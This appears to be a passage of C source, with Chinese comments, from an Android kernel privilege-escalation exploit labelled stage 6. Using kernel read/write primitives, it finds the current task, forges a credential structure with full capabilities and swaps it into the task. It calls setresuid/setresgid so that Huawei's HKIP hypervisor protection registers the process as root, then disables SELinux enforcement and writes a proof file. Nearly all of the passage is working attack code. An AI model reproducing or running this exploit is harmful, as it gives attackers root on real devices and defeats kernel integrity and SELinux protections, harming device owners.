        /* ---------- 阶段 6：per-cpu __entry_task → current task；伪造 cred（E/B 满、P/I=0、uid 2000），
         * 再用合法的 setresgid/setresuid 走 commit_creds，让 hkip_update_xid_root 通过 hvc 把本 pid 注册进
         * HKIP root 位图（参考 NOP 5.10 的 G/D/U/H 转换）。 ---------- */
        int uid0 = 0;
        {
          pin_to_core(0);
          uint64_t off0 = 0;
          ssize_t o1 = noh_kread(hfd, (uintptr_t)(g_text + OFF_PER_CPU_OFFSET), &off0, 8);
          uint64_t eta = g_text + OFF_ENTRY_TASK + off0;
          uint64_t taskp = 0, taskp2 = 0;
          ssize_t o2 = noh_kread(hfd, (uintptr_t)eta, &taskp, 8);
          ssize_t o3 = noh_kread(hfd, (uintptr_t)eta, &taskp2, 8);
          int mypid = (int)getpid();
          LOG("[*] stage6: per_cpu_off0=%016llx task=%016llx/%016llx pid=%d (kread %zd/%zd/%zd)",
              (unsigned long long)off0, (unsigned long long)taskp,
              (unsigned long long)taskp2, mypid, o1, o2, o3);
          if (o2 == 8 && taskp == taskp2 && taskp >= 0xffffffc000000000ULL && mypid > 0 && mypid < 0x8000) {
            uint64_t ic[20];
            memset(ic, 0, sizeof(ic));
            ssize_t q1 = noh_kread(hfd, (uintptr_t)(g_text + OFF_INIT_CRED), ic, sizeof(ic));
            unsigned char fc[160];
            memcpy(fc, ic, 160);
            uint64_t full_caps = ic[6];   /* init_cred.cap_permitted (0x7fffffffff) */
            {
              uint32_t usage = 0x100;
              memcpy(fc + 0x00, &usage, 4);
              for (int i = 0; i < 8; i++) {
                uint32_t v = 2000;
                memcpy(fc + 0x04 + i * 4, &v, 4);
              }
              uint64_t zero = 0;
              memcpy(fc + 0x28, &zero, 8);       /* cap_inheritable = 0 */
              memcpy(fc + 0x30, &zero, 8);       /* cap_permitted = 0 (HKIP 要求) */
              memcpy(fc + 0x38, &full_caps, 8);  /* cap_effective = full */
              memcpy(fc + 0x40, &full_caps, 8);  /* cap_bset = full */
              memcpy(fc + 0x48, &zero, 8);       /* cap_ambient = 0 */
            }
            uintptr_t fake_cred = payload_base + 0x4000;
            ssize_t cw = noh_kwrite(hfd, fake_cred, fc, 160);
            uint64_t chk = 0;
            ssize_t ck = noh_kread(hfd, fake_cred, &chk, 8);
            uint64_t kern_uid = 0;
            noh_kread(hfd, (uintptr_t)(g_text + OFF_INIT_CRED) + 0x30 /* ? */, &kern_uid, 0);
            LOG("[*] stage6: fake_cred=%016zx init_cred_kr=%zd kw=%zd back=%zd usage=%x uid=%u eff=%016llx perm=%016llx",
                (size_t)fake_cred, q1, cw, ck, (unsigned)(chk & 0xffffffffULL),
                (unsigned)((chk >> 32) & 0xffffffffULL),
                (unsigned long long)full_caps, (unsigned long long)0);
            if (q1 == 160 && cw == 160) {
              errno = 0;
              ssize_t w1 = noh_kwrite(hfd, (uintptr_t)(taskp + OFF_TASK_REAL_CRED), &fake_cred, 8);
              int e1 = errno;
              errno = 0;
              ssize_t w2 = noh_kwrite(hfd, (uintptr_t)(taskp + OFF_TASK_CRED), &fake_cred, 8);
              int e2 = errno;
              LOG("[*] stage6: install fake cred real_cred=%zd(e%d) cred=%zd(e%d) -> uid=%u euid=%u",
                  w1, e1, w2, e2, (unsigned)getuid(), (unsigned)geteuid());
              errno = 0;
              long rg = syscall(SYS_setresgid, 0, 0, 0);
              int eg = errno;
              LOG("[*] stage6: setresgid(0,0,0) ret=%ld errno=%d -> gid=%u egid=%u",
                  rg, eg, (unsigned)getgid(), (unsigned)getegid());
              errno = 0;
              long ru = syscall(SYS_setresuid, 0, 0, 0);
              int eu = errno;
              LOG("[*] stage6: setresuid(0,0,0) ret=%ld errno=%d -> uid=%u euid=%u",
                  ru, eu, (unsigned)getuid(), (unsigned)geteuid());
              {
                uint8_t ub = 0, gb = 0;
                noh_kread(hfd, (uintptr_t)(g_text + OFF_HKIP_UID_BITS + (unsigned)(mypid >> 3)), &ub, 1);
                noh_kread(hfd, (uintptr_t)(g_text + OFF_HKIP_GID_BITS + (unsigned)(mypid >> 3)), &gb, 1);
                LOG("[*] stage6: hkip root bits uid=%02x gid=%02x (mask=%02x)",
                    (unsigned)ub, (unsigned)gb, (unsigned)(1u << (mypid & 7)));
              }
              if (getuid() == 0 && geteuid() == 0) {
                uid0 = 1;
                int efd = open("/sys/fs/selinux/enforce", O_WRONLY | O_CLOEXEC);
                ssize_t ew = -1; int eerr = 0;
                if (efd >= 0) { errno = 0; ew = write(efd, "0\n", 2); eerr = errno; close(efd); }
                int rfd = open("/sys/fs/selinux/enforce", O_RDONLY | O_CLOEXEC);
                char eb[8]; memset(eb, 0, sizeof(eb));
                ssize_t er = -1;
                if (rfd >= 0) { er = read(rfd, eb, 7); close(rfd); }
                LOG("[*] stage6: setenforce write=%zd(errno=%d) read=%zd value='%s'", ew, eerr, er, eb);
                int pf = open("/data/local/tmp/stage6_proof.txt", O_CREAT|O_WRONLY|O_TRUNC|O_CLOEXEC, 0644);
                if (pf >= 0) {
                  const char *m = "uid0 via fake-cred + registered setresuid + hkip hvc\n";
                  ssize_t w = write(pf, m, strlen(m)); (void)w;
                  close(pf);
                }
                struct stat st;
                if (stat("/data/local/tmp/stage6_proof.txt", &st) == 0)
                  LOG("[*] stage6: proof file uid=%u mode=%o", (unsigned)st.st_uid, (unsigned)(st.st_mode & 0777));
                else
                  LOG("[-] stage6: proof stat failed errno=%d", errno);
              }
            }
          }
        }
